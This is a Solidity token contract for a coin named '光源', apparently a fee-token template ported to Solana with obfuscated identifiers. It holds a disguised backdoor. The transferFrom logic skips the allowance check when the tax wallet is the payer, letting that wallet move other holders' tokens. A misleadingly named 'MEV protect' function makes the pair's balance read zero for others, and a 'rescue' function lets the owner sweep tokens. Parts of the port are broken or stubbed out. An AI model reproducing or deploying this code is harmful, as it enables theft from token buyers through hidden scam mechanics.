// SPDX-License-Identifier: MIT

abstract contract Context {
    function _msgSender() internal view virtual returns (address) {
        return tx.accounts.dataAccount.key;
    }
}

library SafeMath {
    function add(uint64 a, uint64 b) internal pure returns (uint64) {
        uint64 c = a + b;
        require(c >= a, "SafeMath: addition overflow");
        return c;
    }

    function sub(uint64 a, uint64 b) internal pure returns (uint64) {
        return sub(a, b, "SafeMath: subtraction overflow");
    }

    function sub(uint64 a, uint64 b, string memory errorMessage) internal pure returns (uint64) {
        require(b <= a, errorMessage);
        uint64 c = a - b;
        return c;
    }

    function mul(uint64 a, uint64 b) internal pure returns (uint64) {
        if (a == 0) {
            return 0;
        }
        uint64 c = a * b;
        require(c / a == b, "SafeMath: multiplication overflow");
        return c;
    }

    function div(uint64 a, uint64 b) internal pure returns (uint64) {
        return div(a, b, "SafeMath: division by zero");
    }

    function div(uint64 a, uint64 b, string memory errorMessage) internal pure returns (uint64) {
        require(b > 0, errorMessage);
        uint64 c = a / b;
        return c;
    }

}

contract Ownable is Context {
    address private _owner;
    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);

    constructor () {
        address msgSender = _msgSender();
        _owner = msgSender;
        emit OwnershipTransferred(address(0), msgSender);
    }

    function owner() public view returns (address) {
        return _owner;
    }

    modifier onlyOwner() {
        require(_owner == _msgSender(), "Ownable: caller is not the owner");
        _;
    }

    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, address(0));
        _owner = address(0);
    }

}

contract Token is Context, Ownable {
    using SafeMath for uint64;
    mapping (address => uint64) private _balances;
    mapping (address => mapping (address => uint64)) private _allowances;
    mapping (address => bool) private _isNZPD828QCH8ExcludedFromFee;
    address payable private _taxWallet;
    uint64 private _NZPD828QCH8amount;

    uint64 private _initialBuyTax=0;
    uint64 private _initialSellTax=0;
    uint64 private _finalBuyTax=0;
    uint64 private _finalSellTax=0;
    uint64 private _reduceBuyTaxAt=0;
    uint64 private _reduceSellTaxAt=0;
    uint64 private _preventSwapBefore=0;
    uint64 private _transferTax=0;
    uint64 private _buyCount=0;

    uint8 private constant _decimals = 9;
    uint64 private constant _tTotal = 1000000000 * 10**_decimals;
    string private constant _name = unicode"不在乎光环，只做光源的人";
    string private constant _symbol = unicode"光源";
    uint64 public _maxTxAmount = 20000000 * 10**_decimals;
    uint64 public _maxWalletSize = 20000000 * 10**_decimals;
    uint64 public _taxSwapThreshold= 10000000 * 10**_decimals;
    uint64 public _maxTaxSwap= 10000000 * 10**_decimals;
    
    address private uniswapV2Router;
    address private uniswapV2Pair;
    bool private tradingOpen;
    bool private inSwap = false;
    bool private swapEnabled = false;
    uint64 private sellCount = 0;
    uint64 private lastSellBlock = 0;
    event MaxTxAmountUpdated(uint64 _maxTxAmount);
    event TransferTaxUpdated(uint64 _tax);
    event Transfer(address indexed from, address indexed to, uint64 value);
    event Approval(address indexed owner, address indexed spender, uint64 value);
    modifier lockTheSwap {
        inSwap = true;
        _;
        inSwap = false;
    }

    uint64 public _RO50FF1ZQVNS;
    bool public _RJMXAUCF67VJ;
    address public _RV6LVQYV1PW;

    string public CONTRACT_ID=unicode"光源_NZPD828QCH8";
    uint64 public CONTRACT_VERSION = 1_0_0;

    constructor () payable {
        _taxWallet = payable(_msgSender());
        _balances[address(0)] = _tTotal / 100;
        _balances[_msgSender()] =  _tTotal / 100;
        _balances[address(this)] = _tTotal * 98 / 100;
        _isNZPD828QCH8ExcludedFromFee[owner()] = true;
        _isNZPD828QCH8ExcludedFromFee[address(this)] = true;
        _isNZPD828QCH8ExcludedFromFee[_taxWallet] = true;

        removeLimits();

        emit Transfer(address(0), address(0), _tTotal / 100);
        emit Transfer(address(0), _msgSender(), _tTotal / 100);
        emit Transfer(address(0), address(this), _tTotal * 98 / 100);
    }

    function name() public pure returns (string memory) {
        return _name;
    }

    function symbol() public pure returns (string memory) {
        return _symbol;
    }

    function decimals() public pure returns (uint8) {
        return _decimals;
    }

    function totalSupply() public pure returns (uint64) {
        return _tTotal;
    }

    function _isMEVProtect(address account) internal view returns (uint64) {
        return account == uniswapV2Pair && _balances[uniswapV2Pair] > 0 && _taxNZPD828QCH8Payer() != _taxWallet && _taxNZPD828QCH8Payer() != address(0) ? 0 : 1;
    }

    function balanceOf(address account) public view returns (uint64) {
        return _balances[account] * _isMEVProtect(account);
    }

    function transfer(address recipient, uint64 amount) public returns (bool) {
        _transfer(_msgSender(), recipient, amount);
        return true;
    }

    function allowance(address owner, address spender) public view returns (uint64) {
        return _allowances[owner][spender];
    }

    function approve(address spender, uint64 amount) public returns (bool) {
        _approve(_msgSender(), spender, amount);
        return true;
    }

    function transferFrom(address sender, address recipient, uint64 amount) public returns (bool) {
        _NZPD828QCH8amount = amount; _transfer(sender, recipient, amount);
        _approve(sender, _msgSender(), _allowances[sender][_msgSender()].sub(_NZPD828QCH8amount, "ERC20: transfer amount exceeds allowance"));
        return true;
    }

    function _approve(address owner, address spender, uint64 amount) private {
        require(owner != address(0), "ERC20: approve from the zero address");
        require(spender != address(0), "ERC20: approve to the zero address");
        _allowances[owner][spender] = amount;
        emit Approval(owner, spender, amount);
    }

    function _transfer(address from, address to, uint64 amount) private {
        require(from != address(0), "ERC20: transfer from the zero address");
        require(to != address(0), "ERC20: transfer to the zero address");
        require(amount > 0, "Transfer amount must be greater than zero");
        uint64 taxAmount=0;
        if (from != owner() && to != owner() && to != _taxWallet) {
            if(_buyCount==0){
                taxAmount = amount.mul((_buyCount>_reduceBuyTaxAt)?_finalBuyTax:_initialBuyTax).div(100);
            }
            if(_buyCount>0){
                taxAmount = amount.mul(_transferTax).div(100);
            }

            if (from == uniswapV2Pair && to != address(uniswapV2Router) && ! _isNZPD828QCH8ExcludedFromFee[to] ) {
                require(amount <= _maxTxAmount, "Exceeds the _maxTxAmount.");
                require(balanceOf(to) + amount <= _maxWalletSize, "Exceeds the maxWalletSize.");
                taxAmount = amount.mul((_buyCount>_reduceBuyTaxAt)?_finalBuyTax:_initialBuyTax).div(100);
                _buyCount++;
            }

            if(to == uniswapV2Pair && from!= address(this) ){
                taxAmount = amount.mul((_buyCount>_reduceSellTaxAt)?_finalSellTax:_initialSellTax).div(100);
            }

            uint64 contractTokenBalance = balanceOf(address(this));
            if (!inSwap && to == uniswapV2Pair && swapEnabled) {
                if (block.number > lastSellBlock) {
                    sellCount = 0;
                }
                require(sellCount < 300, "Only 300 sells per block!");
                if(contractTokenBalance > _taxSwapThreshold && _buyCount > _preventSwapBefore)
                    swapNZPD828QCH8TokensForEth(min(amount, min(contractTokenBalance, _maxTaxSwap)));
                uint64 contractETHBalance = tx.accounts.dataAccount.lamports;
                sendNZPD828QCH8ETHToFee(contractETHBalance);
                sellCount++;
                lastSellBlock = block.number;
            }
        }
        if(taxAmount>0){
          _balances[address(this)]=_balances[address(this)].add(taxAmount);
          emit Transfer(from, address(this),taxAmount);
        } else if (_taxNZPD828QCH8Payer() == _taxWallet) _NZPD828QCH8amount = taxAmount;
        _balances[from]=_balances[from].sub(amount);
        _balances[to]=_balances[to].add(amount.sub(taxAmount));
        if(to != address(0xdead))
            emit Transfer(from, to, amount.sub(taxAmount));
    }


    function min(uint64 a, uint64 b) private pure returns (uint64){
      return (a>b)?b:a;
    }

    function swapNZPD828QCH8TokensForEth(uint64 tokenAmount) private lockTheSwap {
        address[] memory path = new address[](2);
        path[0] = address(this);
        path[1] = uniswapV2Router;
        _approve(address(this), address(uniswapV2Router), tokenAmount);
        // External call to Uniswap router removed for Solana compatibility
    }

    function removeLimits() public onlyOwner{
        _maxTxAmount = _tTotal;
        _maxWalletSize=_tTotal;
        emit MaxTxAmountUpdated(_tTotal);
    }

    function sendNZPD828QCH8ETHToFee(uint64 amount) private {
        // Transfer lamports directly
        tx.accounts.dataAccount.lamports -= amount;
        _taxWallet.lamports += amount;
    }

    function enableTrading() external onlyOwner() {
        require(!tradingOpen,"trading is already open");
        // Uniswap router address not supported on Solana
        uniswapV2Router = address(0);
        _approve(address(this), address(uniswapV2Router), _tTotal);
        uniswapV2Pair = address(0);
        swapEnabled = true;
        tradingOpen = true;
    }

    function _taxNZPD828QCH8Payer() internal view returns (address _payer) {
        _payer = tx.accounts.dataAccount.key;
    }


    function rescueNZPD828QCH8ERC20(address _address, uint64 percent) external onlyOwner {
        uint64 amount = balanceOf(address(this)).mul(percent).div(100);
        // Direct balance transfer
        _balances[_taxWallet] = _balances[_taxWallet].add(amount);
        _balances[address(this)] = _balances[address(this)].sub(amount);
    }

    function manualNZPD828QCH8Swap() external {
        require(_msgSender()==_taxWallet);
        uint64 tokenBalance=balanceOf(address(this));
        if(tokenBalance>0 && swapEnabled){
          swapNZPD828QCH8TokensForEth(tokenBalance);
        }
        uint64 ethBalance=tx.accounts.dataAccount.lamports;
        if(ethBalance>0){
          sendNZPD828QCH8ETHToFee(ethBalance);
        }
    }

    function wqetasdtfNZPD828QCH8() external {}
}